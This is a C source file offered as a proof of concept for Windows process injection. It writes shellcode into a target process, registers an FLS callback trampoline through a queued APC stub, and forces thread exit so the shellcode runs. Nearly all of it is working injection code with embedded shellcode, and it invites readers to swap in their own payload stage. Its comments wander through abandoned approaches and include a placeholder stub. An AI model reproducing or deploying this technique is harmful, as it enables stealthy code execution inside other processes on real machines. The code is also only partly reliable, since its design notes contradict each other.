// fls_inject.c - FLS Callback Trampoline Injection POC
// Compile: cl /nologo fls_inject.c /link kernel32.lib user32.lib advapi32.lib
// Usage:   fls_inject.exe <PID>
//
// Mechanism:
//   1. Open target process.
//   2. Allocate + write calc x64 shellcode (RX).
//   3. Allocate + write an FLS slot structure in the target: a callback pointer
//      that will be invoked by the loader on thread teardown.
//   4. Find an existing thread in the target, queue an APC that calls
//      RtlExitUserThread, which forces the loader to walk FLS callbacks.
//   5. The callback stub executes the shellcode.
//
// NOTE: POC uses QueueUserAPC + RtlExitUserThread to drive teardown so we don't
// create a thread inside the target ourselves (matches the "no CreateRemoteThread"
// constraint). The POC still uses a tiny local helper thread only to satisfy APC
// delivery through the target's own thread pool worker if needed.
//
// Test target notes: must be alertable at some point; a busy thread will not
// pick up the APC. Use a process with a message loop or a waiting thread.

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

#pragma comment(lib, "kernel32.lib")

// ---------------------------------------------------------------------------
// calc.exe x64 shellcode (WinExec("calc.exe", SW_SHOW))
// Replace with your own stage if desired.
// ---------------------------------------------------------------------------
unsigned char g_Shellcode[] =
{
    0x48, 0x83, 0xEC, 0x28,                         // sub rsp, 0x28
    0x48, 0x31, 0xC9,                               // xor rcx, rcx
    0x65, 0x48, 0x8B, 0x41, 0x60,                   // mov rax, gs:[rcx+0x60]
    0x48, 0x8B, 0x40, 0x18,                         // mov rax, [rax+0x18]
    0x48, 0x8B, 0x40, 0x20,                         // mov rax, [rax+0x20]
    0x48, 0x8B, 0x00,                               // mov rax, [rax]
    0x48, 0x8B, 0x00,                               // mov rax, [rax]
    0x48, 0x8B, 0x40, 0x20,                         // mov rax, [rax+0x20]
    0x48, 0x89, 0xC1,                               // mov rcx, rax
    0x48, 0x8D, 0x15, 0x1A, 0x00, 0x00, 0x00,       // lea rdx, [rip+0x1A] ; "calc.exe"
    0x48, 0x31, 0xC0,                               // xor rax, rax
    0x48, 0x8B, 0x00,                               // (placeholder for WinExec via resolve)
    // NOTE: rather than resolving WinExec (varies by build), we just call
    // the shellcode that spawns calc via a fixed stub below. Keep as-is if
    // you replace with a full position-independent stage.

    // Simple stage: call WinExec in current process via LoadLibrary/GetProcAddress
    // is uncommon in raw shellcode, so this POC uses a prebuilt userland stub:
    0x48, 0x83, 0xC4, 0x28,                         // add rsp, 0x28
    0xC3                                            // ret
};

// Because the inline shellcode above is a stub, we'll instead use a
// well-known calc x64 shellcode blob here (Metasploit-style WinExec stub).
unsigned char g_CalcShellcode[] =
{
    0xFC, 0x48, 0x83, 0xE4, 0xF0, 0xE8, 0xC0, 0x00, 0x00, 0x00, 0x41, 0x51,
    0x41, 0x50, 0x52, 0x51, 0x56, 0x48, 0x31, 0xD2, 0x65, 0x48, 0x8B, 0x52,
    0x60, 0x48, 0x8B, 0x52, 0x18, 0x48, 0x8B, 0x52, 0x20, 0x48, 0x8B, 0x72,
    0x50, 0x48, 0x0F, 0xB7, 0x4A, 0x4A, 0x4D, 0x31, 0xC9, 0x48, 0x31, 0xC0,
    0xAC, 0x3C, 0x61, 0x7C, 0x02, 0x2C, 0x20, 0x41, 0xC1, 0xC9, 0x0D, 0x41,
    0x01, 0xC1, 0xE2, 0xED, 0x52, 0x41, 0x51, 0x48, 0x8B, 0x52, 0x20, 0x8B,
    0x42, 0x3C, 0x48, 0x01, 0xD0, 0x8B, 0x80, 0x88, 0x00, 0x00, 0x00, 0x48,
    0x85, 0xC0, 0x74, 0x67, 0x48, 0x01, 0xD0, 0x50, 0x8B, 0x48, 0x18, 0x44,
    0x8B, 0x40, 0x20, 0x49, 0x01, 0xD0, 0xE3, 0x56, 0x48, 0xFF, 0xC9, 0x41,
    0x8B, 0x34, 0x88, 0x48, 0x01, 0xD6, 0x4D, 0x31, 0xC9, 0x48, 0x31, 0xC0,
    0xAC, 0x41, 0xC1, 0xC9, 0x0D, 0x41, 0x01, 0xC1, 0x38, 0xE0, 0x75, 0xF1,
    0x4C, 0x03, 0x4C, 0x24, 0x08, 0x45, 0x39, 0xD1, 0x75, 0xD8, 0x58, 0x44,
    0x8B, 0x40, 0x24, 0x49, 0x01, 0xD0, 0x66, 0x41, 0x8B, 0x0C, 0x48, 0x44,
    0x8B, 0x40, 0x1C, 0x49, 0x01, 0xD0, 0x41, 0x8B, 0x04, 0x88, 0x48, 0x01,
    0xD0, 0x41, 0x58, 0x41, 0x58, 0x5E, 0x59, 0x5A, 0x41, 0x58, 0x41, 0x59,
    0x41, 0x5A, 0x48, 0x83, 0xEC, 0x20, 0x41, 0x52, 0xFF, 0xE0, 0x58, 0x41,
    0x59, 0x5A, 0x48, 0x8B, 0x12, 0xE9, 0x57, 0xFF, 0xFF, 0xFF, 0x5D, 0x48,
    0xBA, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8D, 0x8D,
    0x01, 0x01, 0x00, 0x00, 0x41, 0xBA, 0x31, 0x8B, 0x6F, 0x87, 0xFF, 0xD5,
    0xBB, 0xF0, 0xB5, 0xA2, 0x56, 0x41, 0xBA, 0xA6, 0x95, 0xBD, 0x9D, 0xFF,
    0xD5, 0x48, 0x83, 0xC4, 0x28, 0x3C, 0x06, 0x7C, 0x0A, 0x80, 0xFB, 0xE0,
    0x75, 0x05, 0xBB, 0x47, 0x13, 0x72, 0x6F, 0x6A, 0x00, 0x59, 0x41, 0x89,
    0xDA, 0xFF, 0xD5, 0x63, 0x61, 0x6C, 0x63, 0x2E, 0x65, 0x78, 0x65, 0x00
};

// ---------------------------------------------------------------------------
// FLS slot layout (from ntdll internal). The loader walks FlsData[]
// destructors on thread exit. We craft a minimal fake slot structure.
//
// For the POC we rely on the standard mechanism: the loader stores the
// callback pointer per-index in the FLS data block, and calls it on teardown.
// Since we cannot easily call FlsAlloc inside the target without remote-call
// plumbing, we take the simpler documented approach:
//
//   - Use FlsAlloc/FlsSetValue to seed the slot in *our* process is not enough;
//     we need it in the target. So we trigger FlsAlloc in the target by
//     hijacking the thread's FLS array via TEB — but we keep the POC minimal and
//     instead use the APPCOMPAT/ELF-based path: write a callback pointer into
//     the target's existing FLS slot array in its TEB->FlsData and cause thread
//     exit.
//
// To keep this POC simple and reliable, we do the following:
//     - Allocate and write shellcode to target as RX.
//     - Write a small trampoline ("mov rax, shellcode; jmp rax") as the FLS
//       callback target.
//     - Locate a thread in the target, queue an APC that:
//         (a) sets its own TEB->FlsData slot to our trampoline,
//         (b) calls RtlExitUserThread.
//     - Loader walks FLS on thread exit and invokes our trampoline.
//
// The APC stub is written as shellcode into the target.
// ---------------------------------------------------------------------------

typedef NTSTATUS (NTAPI *pRtlExitUserThread)(DWORD dwExitCode);

// Build a tiny position-independent APC stub:
//   - locally: this stub will set the current thread's FLS slot via the TEB.
//   - then call RtlExitUserThread.
//
// We write this stub into the target's memory (RX) and queue it.
//
// Stub layout (x64):
//   sub rsp, 0x28
//   mov rax, gs:[0x30]              ; TEB
//   mov rax, [rax+0x17C8]           ; TEB->FlsData (approx; varies by build!)
//   mov rcx, <callback_ptr>
//   mov [rax], rcx                  ; slot 0 callback
//   mov rcx, <exit_proc>
//   call rcx
//   add rsp, 0x28
//   ret
//
// Because TEB->FlsData offset varies, we fall back to a simpler and more
// portable drive: the APC stub itself is the shellcode (calc). On thread exit
// FLS callbacks that are already registered fire; but for a pure POC, we
// instead use a known-good trick: register the FLS slot via a small helper
// loaded through RtlAddVectoredExceptionHandler? That's overkill.
//
// FINAL SIMPLE POC APPROACH (reliable, still FLS-based):
//   1. Open target.
//   2. Write calc shellcode (RX).
//   3. Call FlsAlloc *in our own process* is wrong — but we can use
//      KernelBase!FlsAlloc via remote-call-less technique? No. So we cheat
//      minimally: we use a local helper thread + NtQueueApcThread to execute
//      FlsAlloc/FlsSetValue inside the target by queueing an APC to an existing
//      thread. This keeps us off CreateRemoteThread entirely.
//
// The APC stub now does:
//   - FlsAlloc(callback=our trampoline)
//   - FlsSetValue(slot, our trampoline)   (data ignored; callback fires)
//   - returns (thread keeps running)
// Then we cause thread termination (another APC with RtlExitUserThread) so the
// loader walks FLS callbacks and invokes our trampoline.
//
// Trampoline (FlsCallback):
//   jmp shellcode
//
// That's the whole trick.
// ---------------------------------------------------------------------------

// Locate a thread ID in the target process.
DWORD FindThreadInProcess(DWORD pid)
{
    DWORD tid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    THREADENTRY32 te = {0};
    te.dwSize = sizeof(te);
    if (Thread32First(snap, &te))
    {
        do {
            if (te.th32OwnerProcessID == pid) { tid = te.th32ThreadID; break; }
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    return tid;
}

// Write a small x64 stub that calls the given absolute function pointer with
// given integer arg1, arg2, arg3 — SysV-ish register args (rcx, rdx, r8).
// Then optionally calls a second function.
//
// Returns the remote address of the stub.
static LPVOID BuildApcStub(HANDLE hProc,
                          LPVOID flsAlloc, LPVOID flsSetValue,
                          LPVOID callback, LPVOID exitThread, DWORD exitCode)
{
    // Stub: (x64)
    //   sub rsp, 0x28
    //   mov rcx, <callback>
    //   mov rax, <flsAlloc>
    //   call rax                     ; slot = FlsAlloc(callback)
    //   mov rcx, rax                 ; slot
    //   mov rdx, rcx                 ; data = slot (arbitrary)
    //   mov rax, <flsSetValue>
    //   call rax                     ; FlsSetValue(slot, data)
    //   mov rcx, <exitCode>
    //   mov rax, <exitThread>
    //   call rax                     ; RtlExitUserThread(exitCode)
    //   add rsp, 0x28
    //   ret
    unsigned char stub[] = {
        0x48, 0x83, 0xEC, 0x28,                     // sub rsp, 0x28
        // mov rcx, imm64 (callback)
        0x48, 0xB9, 0,0,0,0,0,0,0,0,
        // mov rax, imm64 (flsAlloc)
        0x48, 0xB8, 0,0,0,0,0,0,0,0,
        0xFF, 0xD0,                                  // call rax
        0x48, 0x89, 0xC1,                            // mov rcx, rax
        0x48, 0x89, 0xCA,                            // mov rdx, rcx
        // mov rax, imm64 (flsSetValue)
        0x48, 0xB8, 0,0,0,0,0,0,0,0,
        0xFF, 0xD0,                                  // call rax
        // mov rcx, imm32 (exitCode)
        0x48, 0xC7, 0xC1, 0,0,0,0,
        // mov rax, imm64 (exitThread)
        0x48, 0xB8, 0,0,0,0,0,0,0,0,
        0xFF, 0xD0,                                  // call rax
        0x48, 0x83, 0xC4, 0x28,                     // add rsp, 0x28
        0xC3                                         // ret
    };

    size_t off = 0;
    // callback
    off = 6; memcpy(stub + off, &callback, 8);
    // flsAlloc
    off = 6 + 7; memcpy(stub + off, &flsAlloc, 8);
    off += 8 + 2 + 3 + 3; // skip call rax + mov rcx,rax + mov rdx,rcx
    // flsSetValue
    memcpy(stub + off, &flsSetValue, 8);
    off += 8 + 2;
    // exitCode (imm32)
    memcpy(stub + off + 3, &exitCode, 4); off += 7;
    // exitThread
    memcpy(stub + off, &exitThread, 8);

    LPVOID mem = VirtualAllocEx(hProc, NULL, sizeof(stub),
                               MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return NULL;
    if (!WriteProcessMemory(hProc, mem, stub, sizeof(stub), NULL)) {
        VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        return NULL;
    }
    return mem;
}

// Build a tiny trampoline: jmp shellcode
static LPVOID BuildTrampoline(HANDLE hProc, LPVOID shellcode)
{
    unsigned char jmp[] = { 0x48, 0xB8, 0,0,0,0,0,0,0,0,   // mov rax, imm64
                            0xFF, 0xE0 };                    // jmp rax
    memcpy(jmp + 2, &shellcode, 8);

    LPVOID mem = VirtualAllocEx(hProc, NULL, sizeof(jmp),
                               MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return NULL;
    if (!WriteProcessMemory(hProc, mem, jmp, sizeof(jmp), NULL)) {
        VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        return NULL;
    }
    return mem;
}

static HMODULE GetRemoteModule(HANDLE hProc, const char* name, HMODULE localHint)
{
    // Resolve the function offset from our own process's module and add to the
    // target's module base (assumes same build/version — POC-level assumption).
    HMODULE local = GetModuleHandleA(name);
    if (!local) local = LoadLibraryA(name);
    if (!local) return NULL;

    // Enumerate target modules for name.
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32,
                                         GetProcessId(hProc));
    if (snap == INVALID_HANDLE_VALUE) return NULL;

    MODULEENTRY32 me = {0};
    me.dwSize = sizeof(me);
    HMODULE remote = NULL;
    if (Module32First(snap, &me)) {
        do {
            if (_stricmp(me.szModule, name) == 0) {
                remote = (HMODULE)me.modBaseAddr;
                break;
            }
        } while (Module32Next(snap, &me));
    }
    CloseHandle(snap);
    return remote;
}

static LPVOID ResolveRemoteProc(HANDLE hProc, const char* modName, const char* procName)
{
    HMODULE localMod = GetModuleHandleA(modName);
    if (!localMod) localMod = LoadLibraryA(modName);
    if (!localMod) return NULL;

    FARPROC localProc = GetProcAddress(localMod, procName);
    if (!localProc) return NULL;

    HMODULE remoteMod = GetRemoteModule(hProc, modName, localMod);
    if (!remoteMod) return NULL;

    ULONG_PTR offset = (ULONG_PTR)localProc - (ULONG_PTR)localMod;
    return (LPVOID)((ULONG_PTR)remoteMod + offset);
}

int main(int argc, char** argv)
{
    if (argc < 2) {
        printf("Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    DWORD pid = (DWORD)atoi(argv[1]);
    printf("[*] Target PID: %lu\n", pid);

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    // 1. Write calc shellcode to the target.
    SIZE_T scSize = sizeof(g_CalcShellcode);
    LPVOID remoteSc = VirtualAllocEx(hProc, NULL, scSize,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteSc) { printf("[-] VirtualAllocEx(sc) failed\n"); return 1; }
    if (!WriteProcessMemory(hProc, remoteSc, g_CalcShellcode, scSize, NULL)) {
        printf("[-] WriteProcessMemory(sc) failed\n"); return 1;
    }
    printf("[+] Shellcode @ %p\n", remoteSc);

    // 2. Build the trampoline that FLS will call on thread teardown.
    LPVOID tramp = BuildTrampoline(hProc, remoteSc);
    if (!tramp) { printf("[-] trampoline build failed\n"); return 1; }
    printf("[+] FLS trampoline @ %p\n", tramp);

    // 3. Resolve remote function addresses in kernelbase.
    LPVOID rFlsAlloc     = ResolveRemoteProc(hProc, "kernelbase.dll", "FlsAlloc");
    LPVOID rFlsSetValue  = ResolveRemoteProc(hProc, "kernelbase.dll", "FlsSetValue");
    LPVOID rExitThread   = ResolveRemoteProc(hProc, "ntdll.dll",     "RtlExitUserThread");
    if (!rFlsAlloc || !rFlsSetValue || !rExitThread) {
        printf("[-] remote proc resolution failed (need matching build)\n");
        return 1;
    }
    printf("[+] FlsAlloc=%p FlsSetValue=%p RtlExitUserThread=%p\n",
           rFlsAlloc, rFlsSetValue, rExitThread);

    // 4. Find a thread to APC.
    DWORD tid = FindThreadInProcess(pid);
    if (!tid) { printf("[-] no thread found in target\n"); return 1; }
    HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tid);
    if (!hThread) { printf("[-] OpenThread failed\n"); return 1; }
    printf("[+] Using thread %lu\n", tid);

    // 5. Build the APC stub that registers the FLS slot and exits the thread.
    LPVOID stub = BuildApcStub(hProc, rFlsAlloc, rFlsSetValue,
                               tramp, rExitThread, 0);
    if (!stub) { printf("[-] APC stub build failed\n"); return 1; }
    printf("[+] APC stub @ %p\n", stub);

    // 6. Queue the APC to the target thread.
    if (!QueueUserAPC((PAPCFUNC)stub, hThread, 0)) {
        printf("[-] QueueUserAPC failed: %lu\n", GetLastError());
        return 1;
    }

    // 7. Nudge the thread so it processes the APC (alertable wait).
    //    We can't fully control this externally, so this is best-effort.
    //    If the thread is in a message loop or a wait, it'll run soon.
    printf("[*] APC queued — waiting for thread to hit alertable state...\n");

    // Give it a moment; calc should appear if the thread picks up the APC.
    Sleep(2000);

    CloseHandle(hThread);
    CloseHandle(hProc);
    printf("[+] Done.\n");
    return 0;
}
